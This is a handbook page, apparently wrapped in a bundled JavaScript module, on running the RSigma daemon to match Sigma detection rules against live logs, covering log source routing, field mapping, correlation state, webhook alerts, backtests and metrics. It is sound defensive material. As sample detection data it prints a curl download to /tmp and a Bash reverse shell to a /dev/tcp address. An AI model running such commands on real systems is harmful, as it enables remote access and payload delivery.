var e=`---
icon: rsigma
title: RSigma
description: Match Sigma rules on a live log stream without a SIEM, and avoid the default settings that fire the wrong rules or lose one.
badges: ["Linux servers", "log pipelines"]
---

> [!TIP] Page summary
> - Turn on \`--logsource-routing\` and tag each event with its product, or Windows rules fire on Linux events.
> - Start the daemon with \`--strict-rules\`, so a broken file can't remove a rule from it.
> - Save correlation counts with \`--state-db\`, and name your time field with \`--timestamp-field\`.
> - Keep a file of detections next to the webhook, which can drop alerts.
> - Test the rule folder with \`rsigma rule backtest\` on each pull request.

If a log is too expensive to index in your SIEM, you can still check each event as it arrives. [RSigma](https://github.com/timescale/rsigma) evaluates Sigma rules directly, without translating them into a query language. It's the engine behind the Studio and the test events in this handbook, and you can run it without a SIEM.

RSigma doesn't store the events. Send a copy to object storage or a [data lake](/docs/datalake) so you have the evidence to investigate an alert.

The commands here ran on RSigma 0.31.0. Pin that version for the examples and read the changelog before upgrading. Recent releases changed defaults including the listening address.

## Log shipper to alert

<Flow title="Events matched before storage" mode="push" :steps="[
  { label: 'Log shipper', kind: 'service', sub: 'Alloy, Vector, Fluent Bit', etl: ['extract', 'transform'], group: 'Host' },
  { label: 'RSigma daemon', kind: 'service', sub: 'rules held in memory', via: 'OTLP or HTTP', accent: true, icon: 'rsigma', group: 'Detection server' },
  { label: 'Detections', kind: 'action', sub: 'a file for each match, a webhook for the urgent ones', via: 'JSON' },
]" />

The daemon loads the rule folder, listens for events over HTTP and [OTLP](https://github.com/timescale/rsigma/blob/main/docs/content/guide/otlp-integration.md), and writes one JSON line per detection.

\`\`\`bash
rsigma engine daemon -r rules/ --strict-rules \\
  --input http --api-addr 127.0.0.1:9090 \\
  --logsource-routing --event-logsource product=linux \\
  --state-db /var/lib/rsigma/state.db --suppress 5m \\
  --output file:///var/log/rsigma/detections.ndjson \\
  --webhook webhooks.yml --include-event \\
  --dlq file:///var/log/rsigma/undelivered.ndjson
\`\`\`

Without \`--input\` the daemon exits at once under systemd. It reads \`stdin\` by default, and systemd closes that. On any address but loopback it refuses to start without TLS and a token. Whoever can post events can also trigger alerts. The project documents a [systemd unit](https://github.com/timescale/rsigma/blob/main/docs/content/deployment/systemd.md) and a [container image](https://github.com/timescale/rsigma/blob/main/docs/content/deployment/docker.md).

A new rule sees only events that arrive after it loads. To look back, run \`rsigma engine eval -r rules/ -e @events.ndjson\` over the stored logs.

## Log source routing

With all of SigmaHQ's \`rules/\` folder loaded and default settings, this event from a Linux server matches six rules.

\`\`\`json
{"product": "linux", "category": "process_creation", "Image": "/usr/bin/curl", "CommandLine": "curl -k https://192.0.2.10/x -o /tmp/x"}
\`\`\`

| Rule that fired | Written for |
| --- | --- |
| Curl Usage on Linux | Linux process creation |
| Usage Of Web Request Commands And Cmdlets | Windows process creation |
| Execution of Suspicious File Type Extension | Windows process creation |
| Execution Of Non-Existing File | Windows process creation |
| Potential Defense Evasion Via Raw Disk Access By Uncommon Tools | Sysmon event 9 |
| Publicly Accessible RDP Service | Zeek RDP logs |

Before reading on, try to work out why the last one matches an event with no network fields.

> [!SUCCESS]- Show the answer
> RSigma ignores \`logsource\` unless you turn routing on, so each rule runs on each event. The Zeek rule selects connections whose source address is outside a list of private ranges, using \`not\`. An event with no source address passes that test. [Field availability](/docs/field-availability) covers negated conditions on missing fields.

\`--logsource-routing\` skips a rule when its product, category or service conflicts with the event's. The same event then matches only the first rule. Events without tags still run against each rule. Have the shipper add \`product\`, or run one daemon per source with \`--event-logsource product=linux\`, as the command above does for a fleet of Linux servers that all send to the same address.

## Field mapping

RSigma reads pySigma [pipeline files](/docs/data-quality/field-mapping), and ships \`ecs_windows\`, \`ecs_linux\` and \`sysmon\`. Without the right one, a rule finds none of its fields and stays quiet. \`engine explain\` shows which part of a rule failed on one event.

\`\`\`bash
rsigma engine explain -r rules/whoami.yml \\
  -e '{"process": {"command_line": "whoami /all"}}'
\`\`\`

\`\`\`text
Whoami with /all (1b0d3c6e-5a2f-4c8e-9d1b-7f3a2c4e6d10): NO MATCH
  FAIL selection
    FAIL Image|endswith "\\\\whoami.exe" (field absent)
    FAIL CommandLine|one_of " [\\\\-/\\\\x{2013}\\\\x{2014}\\\\x{2015}]all" (field absent)
\`\`\`

Adding \`-p ecs_windows\` maps both fields to ECS names. For the whole rule folder, start the daemon with \`--observe-fields\` and read \`/api/v1/fields/missing\` after a day. It lists the fields your rules read and your events don't carry, with the rules that need each one.

EVTX files keep their fields under \`Event.EventData\`. SigmaHQ's own \`whoami /priv\` recording matches nothing until a filter lifts them out.

\`\`\`bash
rsigma engine eval -r rules/windows/ -e @recording.evtx \\
  --jq '.Event | .EventData + {EventID: .System.EventID, Channel: .System.Channel}'
\`\`\`

A raw syslog line gives you \`hostname\`, \`appname\` and the text, with no user or address field. Extract \`src_ip\` and \`user\` in the shipper before a [correlation](/docs/correlation) groups by them.

## Correlation state

Correlations count on event time, in a sliding window for each \`group-by\` value. This rule alerts on five failed logins from one address.

\`\`\`yaml
title: sshd failed password
id: 3d2f5e80-7c41-4eaf-9f3d-915c4e608f32
name: sshd_failed_password
logsource:
  product: linux
  service: sshd
detection:
  selection:
    message|contains: 'Failed password'
  condition: selection
level: low
---
title: SSH password guessing
id: 4e306f91-8d52-4fb0-a04e-a26d5f719043
correlation:
  type: event_count
  rules:
    - sshd_failed_password
  group-by:
    - src_ip
  timespan: 5m
  condition:
    gte: 5
level: high
\`\`\`

Before reading on, look at these five events, one failure a day, and try to say why RSigma reports password guessing within five minutes.

\`\`\`json
{"time": "2026-11-01T10:00:00Z", "src_ip": "192.0.2.44", "message": "Failed password for root"}
{"time": "2026-11-02T10:00:00Z", "src_ip": "192.0.2.44", "message": "Failed password for root"}
{"time": "2026-11-03T10:00:00Z", "src_ip": "192.0.2.44", "message": "Failed password for root"}
{"time": "2026-11-04T10:00:00Z", "src_ip": "192.0.2.44", "message": "Failed password for root"}
{"time": "2026-11-05T10:00:00Z", "src_ip": "192.0.2.44", "message": "Failed password for root"}
\`\`\`

> [!SUCCESS]- Show the answer
> \`time\` isn't one of the field names RSigma looks for, such as \`@timestamp\`, \`timestamp\` and \`EventTime\`. It falls back to the clock of the machine it runs on, and all five events arrive in the same second. With \`--timestamp-field time\` the alert goes away. The same happens on a live stream when a shipper reconnects and sends an hour of backlog.

Restarts, repeat alerts and missing fields also change what a correlation reports.

| Setting | Without it |
| --- | --- |
| \`--state-db\` | A restart sets the counts back to zero. With it, four failures before a restart and one after still alerted |
| \`--suppress 5m\` | The fifth failure alerts, and so does each one after it. A burst of eight sent four alerts |
| A \`group-by\` field in each event | Events without \`src_ip\` are left out of the count, with no error |

## Alerts by webhook

A webhook file holds a URL, a template and the levels that go there.

\`\`\`yaml [webhooks.yml]
webhooks:
  - id: chat-high
    kind: detection
    url: https://hooks.slack.com/services/\${SLACK_WEBHOOK_PATH}
    headers:
      Content-Type: application/json
    body: |
      {"text": "\${detection.rule.title} (\${detection.rule.level}) on \${detection.event.host}: \${detection.fields.CommandLine}"}
    scope:
      levels: [high, critical]
\`\`\`

A Bash reverse shell on \`web01\` sends the text below.

\`\`\`text
Bash reverse shell (high) on web01.example.com: bash -i >& /dev/tcp/192.0.2.10/443
\`\`\`

The server's name is blank in the message unless you pass \`--include-event\`, which fills \`detection.event\`. Correlations need a second entry with \`kind: correlation\`, where \`\${correlation.group_key.src_ip}\` holds the address.

Webhooks can lose alerts. RSigma tries each delivery three times by default and drops new ones while the queue is full, so treat the detections file as the record and ship it to wherever your team [triages alerts](/docs/scoring).

## Rule changes

A broken rule file takes its rule out of the running daemon. It reloads when a file in the rule folder changes, logs the one it can't parse, and counts the reload as a success. In a test with one broken file, the daemon went from three detection rules to two while \`rsigma_reloads_failed_total\` stayed at 0.

\`--strict-rules\` refuses the file. All three rules keep running and the counter goes up, so alert on it, as the daemon stays on yesterday's rules until someone fixes the file.

## Backtests in CI

\`rule backtest\` replays recorded events and compares how often each rule fired with what you expect, for correlations too. \`unexpected_detections: fail\` also catches a rule that starts firing on another rule's events.

\`\`\`yaml [expectations.yml]
defaults:
  unexpected_detections: fail
expectations:
  - rule: 1b0d3c6e-5a2f-4c8e-9d1b-7f3a2c4e6d10 # Whoami with /all
    corpus: whoami.ndjson
    exactly: 1
  - rule: 4e306f91-8d52-4fb0-a04e-a26d5f719043 # SSH password guessing
    corpus: ssh.ndjson
    exactly: 1
  - rule: 3d2f5e80-7c41-4eaf-9f3d-915c4e608f32 # the rule it counts
    corpus: ssh.ndjson
    exactly: 5
\`\`\`

\`\`\`bash
rsigma rule validate rules/
rsigma rule backtest -r rules/ --corpus tests/ \\
  --expectations expectations.yml --junit backtest.xml
\`\`\`

A backtest also counts matches of a correlation's base rule, which the daemon keeps to itself. Without the last entry the run fails with five unexpected fires. Both commands exit with an error code that stops a pull request.

<Cards>
  <Card href="/docs/detection-as-code/testing">Test layers and a pull request workflow for a rule repository.</Card>
</Cards>

These tests prove the rule on RSigma. If the same rules also deploy to Splunk or Sentinel, test the [converted query](/docs/platforms#sigma-and-native-queries) there as well.

## Daemon health

Prometheus reads \`/metrics\` on the API address. These five show a detection problem before an incident does.

| Metric | Alert when |
| --- | --- |
| \`rsigma_reloads_failed_total\` | It rises, because the daemon is running old rules |
| \`rsigma_rule_parse_errors\` | It is above 0, as a rule was left out |
| \`rsigma_events_processed_total\` | It stops rising, the sign of a [silent shipper](/docs/deeper/silent-hosts) |
| \`rsigma_events_without_logsource_total\` | Untagged events arrive and run against each rule |
| \`rsigma_sink_dropped_total\` | A webhook loses alerts |

## References

- [RSigma source code](https://github.com/timescale/rsigma)
- [RSigma: Streaming detection](https://github.com/timescale/rsigma/blob/main/docs/content/guide/streaming-detection.md)
- [RSigma: Log source routing](https://github.com/timescale/rsigma/blob/main/docs/content/guide/logsource-routing.md)
- [RSigma: Processing pipelines](https://github.com/timescale/rsigma/blob/main/docs/content/guide/processing-pipelines.md)
- [RSigma: Webhooks](https://github.com/timescale/rsigma/blob/main/docs/content/guide/webhooks.md)
- [RSigma: Rule backtest](https://github.com/timescale/rsigma/blob/main/docs/content/cli/rule/backtest.md)
- [RSigma: Prometheus metrics](https://github.com/timescale/rsigma/blob/main/docs/content/reference/metrics.md)
- [RSigma: Comparison of Sigma engines](https://github.com/timescale/rsigma/blob/main/docs/content/reference/sigma-engines.md)
`;export{e as default};
//# sourceMappingURL=rsigma-BDWv-KDG.js.map